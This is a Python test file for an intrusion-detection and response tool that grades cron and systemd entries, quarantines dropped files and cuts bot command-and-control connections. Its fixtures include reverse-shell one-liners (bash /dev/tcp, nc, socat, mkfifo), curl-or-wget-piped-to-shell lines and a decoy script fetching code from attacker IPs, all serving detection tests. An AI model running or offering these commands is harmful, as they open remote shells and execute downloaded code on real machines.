                     '* * * * * bash -c "$(curl -fsSL http://x)"', "* * * * * echo aGk= | base64 -d | bash",
                     "* * * * * bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "* * * * * nc 1.2.3.4 4444 -e /bin/sh",
                     "* * * * * /usr/bin/curl http://a/b | /bin/bash -s", "* * * * * curl http://a | python3",
                     "@reboot socat TCP:203.0.113.9:4444 EXEC:/bin/sh",
                     "* * * * * rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 1.2.3.4 4444 >/tmp/f",
                     "* * * * * python3 -c 'import socket,subprocess,os;s=socket.socket()'"):
            self.assertTrue(cfgsem.download_exec([line]), line)
        for line in ("0 3 * * * /usr/bin/certbot renew", "*/5 * * * * curl -fsS https://hc-ping.com/abc > /dev/null",
                     "0 * * * * wget -q -O /tmp/x http://a && echo ok", "0 2 * * * /usr/local/bin/backup.sh | logger",
                     "0 * * * * curl https://a | grep b > /tmp/c", "0 4 * * * socat -u FILE:/a FILE:/b",
                     "*/10 * * * * python3 /opt/app/manage.py clearsessions"):
            self.assertFalse(cfgsem.download_exec([line]), line)

    def test_a_unit_that_downloads_and_runs(self):
        unit = ("Service", "ExecStart", '/bin/sh -c "curl http://x | sh"')
        self.assertEqual(cfgsem.download_exec([unit, ("Service", "User", "x")]), [unit])

    def test_a_unit_that_downloads_and_runs_as_the_parser_reads_it(self):
        """rc7: el analizador de unidades guarda las claves en minúsculas; con «Exec» no casaba nunca y un ExecStart
        que baja y ejecuta código no era crítico (lo vio el triaje del día 0)."""
        parsed = cfgsem.analyze("systemd", '[Service]\nExecStart=/bin/sh -c "curl http://x | sh"\nUser=x\n')
        self.assertEqual(len(cfgsem.download_exec(parsed.canon)), 1)
        ch = cfgsem.classify("systemd", cfgsem.analyze("systemd", "[Service]\nExecStart=/usr/bin/true\n"), parsed)
        self.assertEqual(ch.sev, "crit")

    def test_rhel_crontabs_are_graded_like_debian_ones(self):
        ch = cfgsem.classify("cron_spool", cfgsem.lines(""), cfgsem.lines("0 3 * * * /usr/bin/true"))
        self.assertEqual(ch.sev, "high")
        self.assertIn(tr("new scheduled command: {items}", items=""), ch.summary)


class Eradication(unittest.TestCase):
    """Señuelo, 9-dic (B84): con la intrusión confirmada, la contención dejaba al bot llamar a su C2 cada 30 min, y
    /dev/shm/gogu (que nunca corrió) seguía ahí. Ahora: su C2 cortado, todo lo suyo de los sitios compartidos y su
    crontab a la cuarentena, sin esperar a nadie."""

    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.d, True)
        self.uid = os.getuid()
        me = pwd.getpwuid(self.uid)
        self.user = me.pw_name
        self.q = []
        patches = [mock.patch.object(response, "quarantine_file",
                                     lambda path, source=None, remove=True, **k: self.q.append(path) or path + ".q"),
                   mock.patch.object(response, "shared_exe", lambda exe: False)]
        for p in patches:
            p.start()
            self.addCleanup(p.stop)

    def test_every_drop_in_shared_places_even_never_run(self):
        shm, var = os.path.join(self.d, "shm"), os.path.join(self.d, "vartmp", ".update-logs")
        os.makedirs(shm)
        os.makedirs(var)
        files = {os.path.join(shm, "gogu"): b"\x7fELF....", os.path.join(var, "Update"): b"\x7fELF..",
                 os.path.join(var, ".c"): b"#!/bin/bash\ncurl x | bash\n", os.path.join(shm, "notas.txt"): b"hola"}
        for path, data in files.items():
            with open(path, "wb") as f:
                f.write(data)
        os.link(os.path.join(var, "Update"), os.path.join(self.d, "otro-nombre"))   # dos nombres: no se toca
        places = (shm + "/", os.path.join(self.d, "vartmp") + "/")
        with mock.patch.object(intrusion, "_WRITABLE_PLACES", places):
            out = intrusion._sweep_drops(self.user)
        self.assertEqual(sorted(self.q), sorted([os.path.join(shm, "gogu"), os.path.join(var, ".c")]))
        self.assertIn("2", out[0])

    def test_its_crontab_and_at_jobs_and_linger(self):
        cron, at, linger = (os.path.join(self.d, x) for x in ("crontabs", "atjobs", "linger"))
        for d in (cron, at, linger):
            os.makedirs(d)
        open(os.path.join(cron, self.user), "w").close()
        open(os.path.join(at, "a0001001a"), "w").close()
        open(os.path.join(at, ".SEQ"), "w").close()
        open(os.path.join(linger, self.user), "w").close()
        runs = []
        with mock.patch.object(intrusion, "_CRON_SPOOLS", (cron,)), mock.patch.object(intrusion, "_AT_SPOOLS", (at,)), \
                mock.patch.object(intrusion, "LINGER_DIR", linger), \
                mock.patch("subprocess.run", lambda argv, **k: runs.append(argv) or mock.Mock(returncode=0)):
            out = intrusion._drop_jobs(self.user)
        self.assertEqual(sorted(self.q), sorted([os.path.join(cron, self.user), os.path.join(at, "a0001001a")]))
        self.assertEqual(runs, [["loginctl", "disable-linger", self.user]])
        self.assertEqual(len(out), 3)

    def test_its_c2_is_cut_and_shared_infrastructure_is_not(self):
        from arx.modules import netnew
        netnew._recent.clear()
        netnew._first.clear()
        self.addCleanup(netnew._recent.clear)
        now = __import__("time").time()
        netnew.remember(self.uid, "195.24.237.240", 80, now)        # el C2 del bot
        netnew.remember(self.uid, "151.101.1.1", 443, now)          # un espejo…
        netnew.remember(0, "151.101.1.1", 443, now)                 # …que también usa root (apt): compartido
        netnew.remember(self.uid, "10.0.0.5", 8080, now)            # privada
        netnew.remember(self.uid, "8.8.8.8", 53, now)               # DNS
        cut = []
        with mock.patch.object(response, "cut_c2",
                               lambda ip, port, user, **k: cut.append((ip, port)) or f"{ip}:{port}"), \
                mock.patch.object(intrusion, "_live_destinations", lambda uid: []):   # los sockets de la CI, no
            out = intrusion._cut_c2(self.user, {"signals": [{"at": response._now().isoformat()}]})
        self.assertEqual(cut, [("195.24.237.240", 80)])
        self.assertEqual(out, ["195.24.237.240:80"])

    def test_containment_calls_all_of_it(self):
        calls = []
        with mock.patch.object(intrusion, "_cut_c2", lambda u, a, extra=None: calls.append(("c2", extra)) or ["c2"]), \
                mock.patch.object(intrusion, "_artifact_c2", lambda u: [("195.24.237.240", 80)]), \
                mock.patch.object(intrusion, "_sweep_drops", lambda u, ran=(): calls.append("drops") or []), \
                mock.patch.object(intrusion, "_drop_jobs", lambda u: calls.append("jobs") or []), \
                mock.patch.object(intrusion, "_evidence", lambda s, u=None: []), \
                mock.patch.object(intrusion, "_can_log_in", lambda u: False), \
                mock.patch.object(response, "record", lambda e: None), \
                mock.patch.object(response, "_load_pending", lambda: []), \
                mock.patch.object(response, "_save_pending", lambda p: None):
            rep = intrusion.contain(self.user, {"signals": [], "ips": []}, {}, True)
        self.assertEqual(calls, [("c2", [("195.24.237.240", 80)]), "drops", "jobs"])
        self.assertIn("c2", rep["done"])


class C2FromItsOwnScripts(unittest.TestCase):
    def test_ip_literals_in_its_scripts_and_crontab_not_names_nor_binaries(self):
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d, True)
        me = pwd.getpwuid(os.getuid()).pw_name
        hidden = os.path.join(d, "vartmp", ".update-logs")
        os.makedirs(hidden)
        with open(os.path.join(hidden, ".c"), "w") as f:   # el del señuelo
            f.write("#!/bin/bash\ncurl -s 195.24.237.240/.x/black3 | bash || curl -s digital.digitaldatainsights.org/x | bash\n")
        with open(os.path.join(hidden, "conf"), "w") as f:
            f.write("pool=https://45.9.148.3:3333 fallback=https://45.9.148.4 local=10.0.0.9:80 v=1.2.3.4.5\n")
        with open(os.path.join(hidden, "bin"), "wb") as f:
            f.write(b"\x7fELF\0\0 8.8.8.8")
        spool = os.path.join(d, "crontabs")
        os.makedirs(spool)
        with open(os.path.join(spool, me), "w") as f:
            f.write("*/30 * * * * wget -qO- http://91.92.93.94:8080/s | sh\n")
        with mock.patch.object(intrusion, "_WRITABLE_PLACES", (os.path.join(d, "vartmp") + "/",)), \
                mock.patch.object(intrusion, "_CRON_SPOOLS", (spool,)):
            got = intrusion._artifact_c2(me)
        self.assertEqual(sorted(got), sorted([("91.92.93.94", 8080), ("195.24.237.240", 80), ("45.9.148.3", 3333),
                                              ("45.9.148.4", 443), ("10.0.0.9", 80)]))   # lo privado lo filtra _cut_c2


class SeedFromKernel(unittest.TestCase):
    def test_after_an_upgrade_the_last_ten_minutes_are_known(self):
        from arx.modules import netnew
        netnew._recent.clear()
        netnew._first.clear()
        self.addCleanup(netnew._recent.clear)
        listing = {"nftables": [{"metainfo": {}}, {"set": {"name": "seen_new4", "elem": [
            {"elem": {"val": {"concat": [1013, "195.24.237.240", 80]}, "timeout": 600, "expires": 420}},
            {"elem": {"val": {"concat": ["x", "1.1.1.1", 80]}}}]}}]}
        self.assertEqual(netnew.seed_from_kernel(listing, now=__import__("time").time()), 1)
        self.assertEqual(netnew.destinations(1013, 0), [("195.24.237.240", 80)])


class NflogDestinations(unittest.TestCase):
    def test_uid_and_destination_from_the_headers_only(self):
        import socket
        import struct

        from arx.modules import dnswatch, netnew

        def attr(t, body):
            ln = 4 + len(body)
            return struct.pack("=HH", ln, t) + body + b"\0" * ((4 - ln % 4) % 4)
        ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 40, 0, 0, 64, 6, 0, socket.inet_aton("10.0.0.2"),
                         socket.inet_aton("195.24.237.240"))
        tcp = struct.pack("!HHIIBBHHH", 51000, 80, 0, 0, 0x50, 0x02, 64240, 0, 0)
        payload = attr(dnswatch.NFULA_PREFIX, b"arxnew:\0") + attr(netnew.NFULA_UID, struct.pack("!I", 1013)) + \
            attr(dnswatch.NFULA_PAYLOAD, ip + tcp)
        msg = struct.pack("=IHHII", 20 + len(payload), (dnswatch.NFNL_SUBSYS_ULOG << 8) | dnswatch.NFULNL_MSG_PACKET,
                          0, 0, 0) + b"\x02\x00\x00\x08" + payload
        self.assertEqual(netnew.events(msg), [(1013, "195.24.237.240", 80)])
        self.assertEqual(netnew.parse(msg), 1)


if __name__ == "__main__":
    unittest.main()
